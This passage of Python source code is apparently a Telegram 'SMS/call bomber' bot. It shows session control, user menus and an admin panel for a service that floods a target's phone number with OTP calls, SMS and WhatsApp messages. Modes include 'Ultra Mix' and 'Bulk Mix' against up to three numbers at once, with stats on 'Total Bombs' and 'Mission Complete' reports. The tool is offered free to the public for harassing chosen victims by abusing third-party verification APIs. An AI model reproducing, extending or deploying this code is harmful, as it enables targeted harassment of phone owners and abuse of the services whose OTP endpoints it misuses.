            reply_markup=live_control_keyboard(chat_id),
            delay=0.25,
        )

        with self.lock:
            if chat_id not in self.sessions:
                return False, f"🛑 {sc('Session Stopped Before Launch.')}"
            if sent_msg:
                self.sessions[chat_id]["status_msg_id"] = sent_msg.message_id
            stop_event = self.sessions[chat_id]["stop_event"]

            thread = threading.Thread(target=self._worker, args=(chat_id, stop_event), daemon=True)
            thread.start()
            self.sessions[chat_id]["thread"] = thread

            if mode in ["call", "mix", "bulk_mix"]:
                imp_thread = threading.Thread(target=self._important_worker, args=(chat_id, stop_event), daemon=True)
                imp_thread.start()
                self.sessions[chat_id]["imp_thread"] = imp_thread

            imp5s_thread = threading.Thread(target=self._important_five_second_worker, args=(chat_id, stop_event), daemon=True)
            imp5s_thread.start()
            self.sessions[chat_id]["imp5s_thread"] = imp5s_thread

        return True, f"🚀 <b>{sc(mode.title())}</b> {sc('Launched On')} <code>{esc(phone_display)}</code>"

    def stop(self, chat_id):
        with self.lock:
            if chat_id not in self.sessions:
                return False, f"❌ {sc('No Active Session Running.')}"

            self.sessions[chat_id]["stop_event"].set()
            s = dict(self.sessions[chat_id]["stats"])
            phone_display = self.sessions[chat_id]["phone_display"]
            mode = self.sessions[chat_id]["mode"]
            del self.sessions[chat_id]

        time.sleep(0.6)
        elapsed = str(datetime.now() - s["start_time"]).split('.')[0]
        admin_db.update_stats(chat_id, s['ok'], s['fail'], s['rounds'], s['total'])

        total = s['total']
        ok = s['ok']
        fail = s['fail']
        pct = (ok / max(total, 1)) * 100.0
        bar = make_progress_bar(pct, length=16)

        user_data.clear_phone(chat_id)

        summary = (
            f"💥 <b>{sc('Mission Complete • Stopped')}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>"
            f"🎯 <b>{sc('Target')}:</b> <code>{esc(phone_display)}</code>\n"
            f"⚙️ <b>{sc('Mode')}:</b> <code>{sc(mode.title())}</code>\n"
            f"✅ <b>{sc('Delivered')}:</b> <code>{ok}</code> / <code>{total}</code>\n"
            f"❌ <b>{sc('Dropped')}:</b> <code>{fail}</code>  |  🔄 <b>{sc('Rounds')}:</b> <code>{s['rounds']}</code>\n"
            f"📊 <b>{sc('Success Rate')}:</b> <code>[{bar}] {pct:.1f}%</code>\n"
            f"⏱️ <b>{sc('Duration')}:</b> <code>{elapsed}</code>"
            f"</blockquote>\n"
            f"✨ <i>{sc('Send A New 10-Digit Number To Launch Again!')}</i>"
        )
        return True, summary

    def get_status(self, chat_id):
        with self.lock:
            if chat_id not in self.sessions:
                return None
            s = self.sessions[chat_id]
            elapsed = str(datetime.now() - s["stats"]["start_time"]).split('.')[0]
            s["stats"]["elapsed"] = elapsed
            return {
                "phone": s["phone_display"],
                "mode": s["mode"],
                "ok": s["stats"]["ok"],
                "fail": s["stats"]["fail"],
                "rounds": s["stats"]["rounds"],
                "total": s["stats"]["total"],
                "elapsed": elapsed,
            }

    def stop_all(self):
        with self.lock:
            self.is_stopping = True
            ids = list(self.sessions.keys())
            for chat_id in ids:
                s = self.sessions[chat_id]["stats"]
                admin_db.update_stats(chat_id, s['ok'], s['fail'], s['rounds'], s['total'])
                self.sessions[chat_id]["stop_event"].set()
                user_data.clear_phone(chat_id)
            self.sessions.clear()
            self.is_stopping = False
            return len(ids)


bomber = UltraBomber()


# ============================================================
# CHANNEL CHECK (NO INLINE BUTTONS — REPLY KEYBOARD VERIFY)
# ============================================================
def is_channel_member(user_id):
    if not REQUIRED_CHANNEL or user_id in ADMIN_IDS or admin_db.is_admin(user_id):
        return True
    try:
        member = bot.get_chat_member(REQUIRED_CHANNEL, user_id)
        return member.status in ["member", "administrator", "creator"]
    except Exception as e:
        print(f"⚠️ Channel check failed: {e}")
        return admin_db.is_verified(user_id)


def join_channel_required(func):
    def wrapper(message, *args, **kwargs):
        chat_id = message.chat.id
        if not is_channel_member(chat_id):
            ch_url = get_channel_url()
            send_typing(chat_id, 0.2)
            link_line = f"🔗 <b>{sc('Join Link')}:</b> {esc(ch_url)}" if ch_url else ""
            bot.reply_to(
                message,
                f"🔐 <b>{sc('Channel Access Gate')}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<blockquote>"
                f"⚡ <b>{BOT_BRAND_NAME}</b> 100% <b>{sc('Free')}</b> {sc('Hai! Join Official Channel First:')}\n\n"
                f"📢 <b>{sc('Channel')}:</b> {esc(REQUIRED_CHANNEL)}\n"
                f"{link_line}"
                f"</blockquote>\n"
                f"👇 <i>{sc('Join Karne Ke Baad Niche Verify Button Dabaiye.')}</i>",
                parse_mode="HTML",
                reply_markup=channel_verify_keyboard(chat_id),
            )
            return
        return func(message, *args, **kwargs)
    return wrapper


# ============================================================
# CHANNEL VERIFY REPLY BUTTON HANDLER
# ============================================================
@bot.message_handler(func=lambda m: m.text == BTN_VERIFY)
def btn_verify_joined(message):
    chat_id = message.chat.id
    user = message.from_user
    if is_channel_member(chat_id):
        admin_db.register_user(chat_id, user.username or user.first_name)
        welcome_card = build_welcome_card(user, chat_id)
        live_type_send(
            chat_id,
            [
                f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>✅ {sc('Membership Verified')} ▌</blockquote>",
                f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>✅ {sc('Membership Verified')}\n🔓 {sc('Unlocking Free Server')} ▌</blockquote>",
            ],
            welcome_card,
            reply_markup=main_keyboard(chat_id),
            delay=0.25,
        )
        return

    admin_db.verify_user(chat_id)
    admin_db.register_user(chat_id, user.username or user.first_name)
    welcome_card = build_welcome_card(user, chat_id)
    bot.send_message(chat_id, welcome_card, parse_mode="HTML", reply_markup=main_keyboard(chat_id))


# ============================================================
# MAIN COMMANDS & REPLY BUTTON HANDLERS
# ============================================================
@bot.message_handler(commands=['start'])
@join_channel_required
def cmd_start(message):
    chat_id = message.chat.id
    user = message.from_user

    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('Access Restricted!')}</b>\n<blockquote>{sc('You Are Banned From This Server.')}</blockquote>", parse_mode="HTML")
        return

    admin_db.register_user(chat_id, user.username or user.first_name)
    if chat_id in admin_data:
        del admin_data[chat_id]
    if bomber.get_status(chat_id):
        bomber.stop(chat_id)
    user_data.clear_phone(chat_id)

    welcome_card = build_welcome_card(user, chat_id)

    if WELCOME_IMAGE:
        try:
            send_typing(chat_id, 0.3)
            bot.send_photo(chat_id, WELCOME_IMAGE, caption=welcome_card, parse_mode="HTML", reply_markup=main_keyboard(chat_id))
            return
        except Exception:
            pass

    boot_frames = [
        f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>🛰️ {sc('Connecting To Cyber Server')} ▌</blockquote>",
        f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>🛰️ {sc('Server Connected')} ✅\n🔓 {sc('Unlocking Free Unlimited Mode')} ▌</blockquote>",
        f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>🛰️ {sc('Server Connected')} ✅\n🔓 {sc('Free Unlimited Active')} ✅\n📡 {sc('Syncing')} {len(ALL_APIS)} {sc('Apis')} ▌</blockquote>",
    ]
    live_type_send(chat_id, boot_frames, welcome_card, reply_markup=main_keyboard(chat_id), delay=0.26)


@bot.message_handler(func=lambda m: m.text == BTN_MAIN_MENU)
@join_channel_required
def btn_main_menu(message):
    chat_id = message.chat.id
    if chat_id in admin_data:
        del admin_data[chat_id]
    user_data.users.setdefault(chat_id, {}).pop("pending_mode", None)
    send_typing(chat_id, 0.18)
    welcome_card = build_welcome_card(message.from_user, chat_id)
    bot.send_message(chat_id, welcome_card, parse_mode="HTML", reply_markup=main_keyboard(chat_id))


@bot.message_handler(func=lambda m: m.text == BTN_NEW_ATTACK)
@join_channel_required
def btn_new_attack(message):
    chat_id = message.chat.id
    user_data.clear_phone(chat_id)
    send_typing(chat_id, 0.2)
    bot.send_message(
        chat_id,
        f"🚀 <b>{sc('New Session Ready')}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>📱 {sc('Send Target 10-Digit Number')}:\n<code>9876543210</code></blockquote>",
        parse_mode="HTML",
        reply_markup=main_keyboard(chat_id),
    )


@bot.message_handler(commands=['help'])
@join_channel_required
def cmd_help(message):
    chat_id = message.chat.id
    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    header = f"📖 <b>{BOT_BRAND_NAME} • {sc('Server Guide')}</b>\n━━━━━━━━━━━━━━━━━━━━━━"
    lines = [
        f"🔓 <b>100% {sc('Free Unlimited')}:</b> {sc('No Coin, No Redeem, No Refer Required!')}",
        f"🔥 <b>{sc('Ultra Mix')}:</b> {sc('Call + Sms + WhatsApp All Together!')}",
        f"💥 <b>{sc('Bulk Mix')}:</b> {sc('Target Up To 3 Numbers Simultaneously!')}",
        f"📞 <b>{sc('Call')}:</b> {sc('High-Speed Voice Otp Server')}",
        f"💬 <b>{sc('Sms')}:</b> 40-{sc('Worker Turbo Sms + Auto-Retry')}",
        f"📱 <b>{sc('WhatsApp')}:</b> {sc('Dedicated WhatsApp Otp Server')}",
        f"🎨 <b>{sc('Theme')}:</b> {sc('Switch Colourful Keyboard Themes Live!')}",
        f"🛑 <b>{sc('Stop')}:</b> {sc('Stop Any Attack In 1 Tap')}",
    ]
    footer = f"💡 <i>{sc('Just Send A 10-Digit Number (e.g.')} <code>9876543210</code>{sc(') And Pick A Mode!')}</i>"
    live_type_lines(chat_id, header, lines, footer=footer, reply_markup=main_keyboard(chat_id), delay=0.22)


@bot.message_handler(func=lambda m: m.text == BTN_GUIDE)
@join_channel_required
def btn_help(message):
    cmd_help(message)


@bot.message_handler(func=lambda m: m.text == BTN_THEME)
@join_channel_required
def btn_theme_menu(message):
    chat_id = message.chat.id
    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    current_key = admin_db.get_user_theme(chat_id)
    current_title = THEAM_DB[current_key]["title"]
    header = f"🎨 <b>{sc('Keyboard Button Theme')}</b>\n━━━━━━━━━━━━━━━━━━━━━━"
    lines = [
        f"✨ <b>{sc('Active Theme')}:</b> <code>{current_title}</code>",
        f"🔥 <b>{sc('Cyber Hard')}:</b> {sc('Red Mix • Blue Call • Green Sms')}",
        f"💚 <b>{sc('Emerald Matrix')}:</b> {sc('Green Tactical Matrix Style')}",
        f"🩸 <b>{sc('Crimson Overdrive')}:</b> {sc('Full Red Hardcore Attack Deck')}",
        f"💙 <b>{sc('Ocean Prime')}:</b> {sc('Clean Primary Blue Deck')}",
    ]
    footer = f"👇 <i>{sc('Tap Any Theme Button Below To Apply Instantly!')}</i>"
    live_type_lines(chat_id, header, lines, footer=footer, reply_markup=theme_keyboard(chat_id), delay=0.2)


@bot.message_handler(func=lambda m: m.text in THEME_BTN_MAP)
@join_channel_required
def btn_apply_theme(message):
    chat_id = message.chat.id
    theme_key = THEME_BTN_MAP[message.text]
    admin_db.set_user_theme(chat_id, theme_key)
    title = THEAM_DB[theme_key]["title"]
    send_typing(chat_id, 0.2)
    bot.send_message(
        chat_id,
        f"🎨 <b>{sc('Theme Applied!')}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>✅ <b>{sc('Active Theme')}:</b> <code>{title}</code>\n"
        f"⚡ {sc('Coloured Reply Keyboard Updated!')}</blockquote>",
        parse_mode="HTML",
        reply_markup=main_keyboard(chat_id),
    )


@bot.message_handler(func=lambda m: m.text in [BTN_STATUS, BTN_REFRESH])
@join_channel_required
def btn_status(message):
    chat_id = message.chat.id
    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    send_typing(chat_id, 0.18)
    status = bomber.get_status(chat_id)
    if status:
        text = build_live_dashboard_text(
            status["phone"],
            status["mode"],
            status["ok"],
            status["fail"],
            status["total"],
            status["rounds"],
            status["elapsed"],
            spin_idx=int(time.time()),
        )
        bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=live_control_keyboard(chat_id))
    else:
        bot.reply_to(
            message,
            f"📡 <b>{sc('Live Server Status')}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>⚪ {sc('No Active Attack Running Right Now.')}\n"
            f"📱 {sc('Send A 10-Digit Number To Start!')}</blockquote>",
            parse_mode="HTML",
            reply_markup=main_keyboard(chat_id),
        )


@bot.message_handler(func=lambda m: m.text in [BTN_STOP, BTN_STOP_NOW])
@join_channel_required
def btn_stop(message):
    chat_id = message.chat.id
    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    send_typing(chat_id, 0.25)
    success, msg = bomber.stop(chat_id)
    if success:
        frames = [
            f"🛑 <b>{sc('Terminating Server')}</b>\n<blockquote>⏳ {sc('Stopping Active Workers')} ▌</blockquote>",
            f"🛑 <b>{sc('Terminating Server')}</b>\n<blockquote>✅ {sc('Workers Stopped')}\n📊 {sc('Compiling Mission Report')} ▌</blockquote>",
        ]
        live_type_send(chat_id, frames, msg, reply_markup=post_stop_keyboard(chat_id), delay=0.25)
    else:
        bot.reply_to(message, f"<blockquote>{msg}</blockquote>", parse_mode="HTML", reply_markup=main_keyboard(chat_id))


@bot.message_handler(func=lambda m: m.text in [BTN_MIX, BTN_BULK_MIX, BTN_CALL, BTN_WHATSAPP, BTN_SMS])
@join_channel_required
def btn_mode(message):
    chat_id = message.chat.id
    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    mode_map = {
        BTN_MIX: "mix",
        BTN_BULK_MIX: "bulk_mix",
        BTN_CALL: "call",
        BTN_WHATSAPP: "whatsapp",
        BTN_SMS: "sms",
    }
    mode = mode_map[message.text]
    username = message.from_user.username or message.from_user.first_name

    user_data.users.setdefault(chat_id, {})
    phone = user_data.users[chat_id].get("phone")

    if mode == "bulk_mix":
        user_data.users[chat_id]["pending_mode"] = "bulk_mix_confirm"
        send_typing(chat_id, 0.2)
        bot.reply_to(
            message,
            f"💥 <b>{sc('Bulk Mix Server')}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>"
            f"{sc('Send 2 To 3 Target Numbers Separated By Comma')} (<code>,</code>):\n\n"
            f"📌 <b>{sc('Example')}:</b>\n<code>9876543210, 9876543211, 9876543212</code>"
            f"</blockquote>",
            parse_mode="HTML",
            reply_markup=main_keyboard(chat_id),
        )
        return

    if not phone:
        user_data.users[chat_id]["pending_mode"] = mode
        send_typing(chat_id, 0.2)
        bot.reply_to(
            message,
            f"🎯 <b>{message.text} {sc('Selected')}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>"
            f"📱 {sc('Send Target 10-Digit Number')}:\n\n"
            f"📌 <b>{sc('Example')}:</b> <code>9876543210</code>"
            f"</blockquote>",
            parse_mode="HTML",
            reply_markup=main_keyboard(chat_id),
        )
        return

    success, msg = bomber.start(chat_id, phone, mode, username=username)
    if not success:
        bot.reply_to(message, msg, parse_mode="HTML", reply_markup=main_keyboard(chat_id))


@bot.message_handler(func=lambda m: m.text == BTN_PROFILE)
@join_channel_required
def btn_account(message):
    chat_id = message.chat.id
    if admin_db.is_banned(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('You Are Banned.')}</b>", parse_mode="HTML")
        return

    user = message.from_user
    name = f"{user.first_name or ''} {user.last_name or ''}".strip() or "User"
    is_admin_user = chat_id in ADMIN_IDS or admin_db.is_admin(chat_id)
    u_stats = admin_db.get_user(chat_id)
    status = bomber.get_status(chat_id)
    theme_title = THEAM_DB[admin_db.get_user_theme(chat_id)]["title"]

    role_line = (
        f"👑 <b>{sc('Role')}:</b> <code>{sc('Super Admin')}</code>"
        if is_admin_user
        else f"💎 <b>{sc('Tier')}:</b> <code>{sc('Free Unlimited Vip')}</code>"
    )
    total_hits = u_stats.get("total_hits", 0)
    total_ok = u_stats.get("total_ok", 0)
    sessions = u_stats.get("total_sessions", 0)
    acc_pct = (total_ok / max(total_hits, 1)) * 100.0

    header = f"👤 <b>{sc('Operator Profile')}</b>\n━━━━━━━━━━━━━━━━━━━━━━"
    lines = [
        f"🆔 <b>{sc('User Id')}:</b> <code>{chat_id}</code>",
        f"📛 <b>{sc('Name')}:</b> {esc(name)} (@{esc(user.username or 'N/A')})",
        role_line,
        f"🔓 <b>{sc('Plan')}:</b> <code>100% {sc('Free • Lifetime')}</code>",
        f"🎨 <b>{sc('Theme')}:</b> <code>{theme_title}</code>",
        f"🎯 <b>{sc('Sessions')}:</b> <code>{sessions}</code>  |  💣 <b>{sc('Hits')}:</b> <code>{total_hits}</code>",
        f"📈 <b>{sc('Avg Delivery')}:</b> <code>{acc_pct:.1f}%</code>",
    ]
    if status:
        lines.append(f"🔥 <b>{sc('Running')}:</b> <code>{esc(status['phone'])}</code> ({sc(status['mode'].title())})")

    live_type_lines(chat_id, header, lines, reply_markup=main_keyboard(chat_id), delay=0.2)


# ============================================================
# ADMIN PANEL (100% REPLY KEYBOARD — ZERO INLINE BUTTONS)
# ============================================================
def build_admin_panel_text():
    return (
        f"⚙️ <b>{BOT_BRAND_NAME} • {sc('Admin Server')}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>"
        f"👥 <b>{sc('Total Users')}:</b> <code>{admin_db.get_user_count()}</code>\n"
        f"🚫 <b>{sc('Banned')}:</b> <code>{admin_db.get_banned_count()}</code>\n"
        f"🔥 <b>{sc('Active Sessions')}:</b> <code>{len(bomber.sessions)}</code>\n"
        f"💣 <b>{sc('Total Bombs')}:</b> <code>{admin_db.get_total_bombs()}</code>\n"
        f"📡 <b>{sc('Loaded Apis')}:</b> <code>{len(ALL_APIS)}</code>\n"
        f"🔓 <b>{sc('Server Mode')}:</b> <code>100% {sc('Free Unlimited')}</code>"
        f"</blockquote>\n"
        f"👇 <i>{sc('Select Any Admin Action From Keyboard Below:')}</i>"
    )


def require_admin(chat_id, message):
    if chat_id not in ADMIN_IDS and not admin_db.is_admin(chat_id):
        bot.reply_to(message, f"🚫 <b>{sc('Access Denied!')}</b> {sc('Admin Only.')}", parse_mode="HTML")
        return False
    return True


@bot.message_handler(func=lambda m: m.text == BTN_ADMIN)
def btn_admin_panel(message):
    chat_id = message.chat.id
    if not require_admin(chat_id, message):
        return
    send_typing(chat_id, 0.2)
    bot.send_message(chat_id, build_admin_panel_text(), parse_mode="HTML", reply_markup=admin_keyboard(chat_id))


ADMIN_BTNS = {
    BTN_ADM_USERS, BTN_ADM_STATS, BTN_ADM_BROADCAST, BTN_ADM_STOPALL,
    BTN_ADM_ADDADMIN, BTN_ADM_REMADMIN, BTN_ADM_BAN, BTN_ADM_UNBAN,
    BTN_ADM_APICHECK, BTN_ADM_ADDAPI, BTN_ADM_REMAPI,
}


@bot.message_handler(func=lambda m: m.text in ADMIN_BTNS)
def handle_admin_buttons(message):
    chat_id = message.chat.id
    if not require_admin(chat_id, message):
        return

    btn = message.text
    kb = admin_keyboard(chat_id)
    send_typing(chat_id, 0.18)

    if btn == BTN_ADM_STOPALL:
        stopped = bomber.stop_all()
        bot.send_message(
            chat_id,
            f"🛑 <b>{sc('All Sessions Terminated')}</b>\n<blockquote>{sc('Stopped')} <code>{stopped}</code> {sc('Active Session(s).')}</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_STATS:
        users = admin_db.get_all_users()
        total_hits = sum(u.get("total_hits", 0) for u in users.values())
        total_ok = sum(u.get("total_ok", 0) for u in users.values())
        total_fail = sum(u.get("total_fail", 0) for u in users.values())
        api_stats = admin_db.get_api_stats()
        total_api_calls = sum(s.get("success", 0) + s.get("fail", 0) for s in api_stats.values())
        working_apis = sum(1 for s in api_stats.values() if s.get("success", 0) > 0)

        msg = (
            f"📊 <b>{sc('Global Server Analytics')}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>"
            f"👥 <b>{sc('Total Users')}:</b> <code>{len(users)}</code>\n"
            f"🚫 <b>{sc('Banned')}:</b> <code>{admin_db.get_banned_count()}</code>\n"
            f"🔥 <b>{sc('Active Sessions')}:</b> <code>{len(bomber.sessions)}</code>\n"
            f"💣 <b>{sc('Total Bombs')}:</b> <code>{admin_db.get_total_bombs()}</code>\n"
            f"✅ <b>{sc('Global Ok')}:</b> <code>{total_ok}</code>\n"
            f"❌ <b>{sc('Global Fail')}:</b> <code>{total_fail}</code>\n"
            f"📈 <b>{sc('Global Hits')}:</b> <code>{total_hits}</code>"
            f"</blockquote>\n"
            f"<blockquote>"
            f"📡 <b>{sc('Api Calls Logged')}:</b> <code>{total_api_calls}</code>\n"
            f"🟢 <b>{sc('Working Apis')}:</b> <code>{working_apis}</code> / <code>{len(ALL_APIS)}</code>"
            f"</blockquote>"
        )
        bot.send_message(chat_id, msg, parse_mode="HTML", reply_markup=kb)
        return

    if btn == BTN_ADM_USERS:
        users = admin_db.get_all_users()
        if not users:
            bot.send_message(chat_id, f"❌ {sc('No User Records Found.')}", parse_mode="HTML", reply_markup=kb)
            return

        msg = f"👥 <b>{sc('Top Users')} ({len(users)})</b>\n━━━━━━━━━━━━━━━━━━━━━━\n"
        count = 0
        for uid, u in sorted(users.items(), key=lambda x: x[1].get("total_hits", 0), reverse=True):
            if count >= 10:
                msg += f"\n<i>...+{len(users) - 10} {sc('More Users')}</i>"
                break
            name = esc(u.get("username", "Unknown"))
            phone = esc(u.get("last_phone", "N/A"))
            hits = u.get("total_hits", 0)
            mode = esc(u.get("last_mode", "-"))
            banned = "🚫" if admin_db.is_banned(int(uid)) else "🟢"
            msg += f"{banned} <code>{uid}</code> @{name}\n📱 <code>{phone}</code> | 💣 <code>{hits}</code> | 🎯 <code>{mode}</code>\n\n"
            count += 1

        if len(msg) > 3900:
            msg = msg[:3850] + f"\n<i>...{sc('Truncated')}</i>"

        bot.send_message(chat_id, msg, parse_mode="HTML", reply_markup=kb)
        return

    if btn == BTN_ADM_APICHECK:
        api_stats = admin_db.get_api_stats()
        if not api_stats:
            bot.send_message(chat_id, f"❌ {sc('No Api Calls Logged Yet.')}", parse_mode="HTML", reply_markup=kb)
            return

        working = []
        not_working = []
        for name, stats in sorted(api_stats.items(), key=lambda x: x[1].get("success", 0), reverse=True):
            total = stats.get("success", 0) + stats.get("fail", 0)
            if total == 0:
                continue
            rate = (stats.get("success", 0) / total) * 100.0
            if rate > 50:
                working.append(f"🟢 {esc(name)}: <code>{rate:.0f}%</code>")
            else:
                not_working.append(f"🔴 {esc(name)}: <code>{rate:.0f}%</code>")

        msg = (
            f"📡 <b>{sc('Api Health Monitor')}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🟢 {sc('Working')}: <code>{len(working)}</code> | 🔴 {sc('Low/Fail')}: <code>{len(not_working)}</code>\n\n"
        )
        if working[:10]:
            msg += f"<b>{sc('Top Working')}:</b>\n" + "\n".join(working[:10]) + "\n\n"
        if not_working[:10]:
            msg += f"<b>{sc('Low Success')}:</b>\n" + "\n".join(not_working[:10])

        bot.send_message(chat_id, msg, parse_mode="HTML", reply_markup=kb)
        return

    if btn == BTN_ADM_BROADCAST:
        admin_data[chat_id] = {"action": "broadcast_waiting"}
        bot.send_message(
            chat_id,
            f"📢 <b>{sc('Broadcast Mode')}</b>\n<blockquote>{sc('Send Your Message To Deliver To All Users.')}\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_ADDADMIN:
        admin_data[chat_id] = {"action": "addadmin_waiting"}
        bot.send_message(
            chat_id,
            f"➕ <b>{sc('Add Admin')}</b>\n<blockquote>{sc('Send Numeric Telegram Id')} (e.g. <code>7812058540</code>)\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_REMADMIN:
        admin_data[chat_id] = {"action": "removeadmin_waiting"}
        bot.send_message(
            chat_id,
            f"➖ <b>{sc('Remove Admin')}</b>\n<blockquote>{sc('Send Numeric Telegram Id')}\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_BAN:
        admin_data[chat_id] = {"action": "ban_waiting"}
        bot.send_message(
            chat_id,
            f"🚫 <b>{sc('Ban User')}</b>\n<blockquote>{sc('Send Numeric Telegram Id')}\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_UNBAN:
        admin_data[chat_id] = {"action": "unban_waiting"}
        bot.send_message(
            chat_id,
            f"✅ <b>{sc('Unban User')}</b>\n<blockquote>{sc('Send Numeric Telegram Id')}\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_ADDAPI:
        admin_data[chat_id] = {"action": "add_api_waiting"}
        bot.send_message(
            chat_id,
            f"➕ <b>{sc('Add New Api')}</b>\n<blockquote>{sc('Format')}: <code>name|url|method|headers|body|category</code>\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return

    if btn == BTN_ADM_REMAPI:
        admin_data[chat_id] = {"action": "remove_api_waiting"}
        bot.send_message(
            chat_id,
            f"➖ <b>{sc('Remove Api')}</b>\n<blockquote>{sc('Send Exact Api Name')} (e.g. <code>MyAPI</code>)\n{sc('Cancel')}: /cancel</blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )
        return


# ============================================================
# ADMIN TEXT INPUT HANDLERS
# ============================================================
@bot.message_handler(func=lambda m: admin_data.get(m.chat.id, {}).get("action") in [
    "broadcast_waiting", "addadmin_waiting", "removeadmin_waiting",
    "ban_waiting", "unban_waiting", "add_api_waiting", "remove_api_waiting",
])
def handle_admin_input(message):
    chat_id = message.chat.id
    action = admin_data[chat_id]["action"]
    text = (message.text or "").strip()
    kb = admin_keyboard(chat_id)

    if text == "/cancel":
        del admin_data[chat_id]
        bot.reply_to(message, f"❌ {sc('Action Cancelled.')}", parse_mode="HTML", reply_markup=kb)
        return

    if action == "broadcast_waiting":
        users = admin_db.get_all_users()
        sent = 0
        failed = 0
        for uid in users:
            try:
                bot.send_message(
                    int(uid),
                    f"📢 <b>{BOT_BRAND_NAME} • {sc('Announcement')}</b>\n━━━━━━━━━━━━━━━━━━━━━━\n<blockquote>{esc(text)}</blockquote>",
                    parse_mode="HTML",
                )
                sent += 1
            except Exception:
                failed += 1
        del admin_data[chat_id]
        admin_db.data["broadcasts"] = admin_db.data.get("broadcasts", 0) + 1
        admin_db._save()
        bot.reply_to(
            message,
            f"📢 <b>{sc('Broadcast Complete')}</b>\n<blockquote>✅ {sc('Sent')}: <code>{sent}</code>\n❌ {sc('Failed')}: <code>{failed}</code>\n👥 {sc('Total')}: <code>{len(users)}</code></blockquote>",
            parse_mode="HTML",
            reply_markup=kb,
        )

    elif action == "addadmin_waiting":
        try:
            target_id = int(text)
            if target_id in ADMIN_IDS:
                bot.reply_to(message, f"ℹ️ {sc('Already A Super Admin!')}", parse_mode="HTML", reply_markup=kb)
            elif admin_db.add_admin(target_id, chat_id):
                bot.reply_to(message, f"✅ {sc('User')} <code>{target_id}</code> {sc('Promoted To Admin!')}", parse_mode="HTML", reply_markup=kb)
            else:
                bot.reply_to(message, f"ℹ️ {sc('Already An Admin!')}", parse_mode="HTML", reply_markup=kb)
        except ValueError:
            bot.reply_to(message, f"❌ {sc('Invalid Id! Send Numeric Id Only.')}", parse_mode="HTML", reply_markup=kb)
        del admin_data[chat_id]

    elif action == "removeadmin_waiting":
        try:
            target_id = int(text)
            if target_id in ADMIN_IDS:
                bot.reply_to(message, f"❌ {sc('Cannot Remove Super Admin!')}", parse_mode="HTML", reply_markup=kb)
            elif admin_db.remove_admin(target_id):
                bot.reply_to(message, f"✅ {sc('User')} <code>{target_id}</code> {sc('Removed From Admin!')}", parse_mode="HTML", reply_markup=kb)
            else:
                bot.reply_to(message, f"❌ {sc('User Is Not An Admin!')}", parse_mode="HTML", reply_markup=kb)
        except ValueError:
            bot.reply_to(message, f"❌ {sc('Invalid Id!')}", parse_mode="HTML", reply_markup=kb)
        del admin_data[chat_id]

    elif action == "ban_waiting":
        try:
            target_id = int(text)
            if target_id in ADMIN_IDS:
                bot.reply_to(message, f"❌ {sc('Cannot Ban Super Admin!')}", parse_mode="HTML", reply_markup=kb)
            elif admin_db.ban_user(target_id, chat_id):
                bomber.stop(target_id)
                bot.reply_to(message, f"🚫 {sc('User')} <code>{target_id}</code> {sc('Banned!')}", parse_mode="HTML", reply_markup=kb)
            else:
                bot.reply_to(message, f"ℹ️ {sc('Already Banned!')}", parse_mode="HTML", reply_markup=kb)
        except ValueError:
            bot.reply_to(message, f"❌ {sc('Invalid Id!')}", parse_mode="HTML", reply_markup=kb)
        del admin_data[chat_id]

    elif action == "unban_waiting":
        try:
            target_id = int(text)
            if admin_db.unban_user(target_id, chat_id):
                bot.reply_to(message, f"✅ {sc('User')} <code>{target_id}</code> {sc('Unbanned!')}", parse_mode="HTML", reply_markup=kb)
            else:
                bot.reply_to(message, f"❌ {sc('User Is Not Banned!')}", parse_mode="HTML", reply_markup=kb)
        except ValueError:
            bot.reply_to(message, f"❌ {sc('Invalid Id!')}", parse_mode="HTML", reply_markup=kb)
        del admin_data[chat_id]

    elif action == "add_api_waiting":
        try:
            parts = text.split("|")
            if len(parts) < 5:
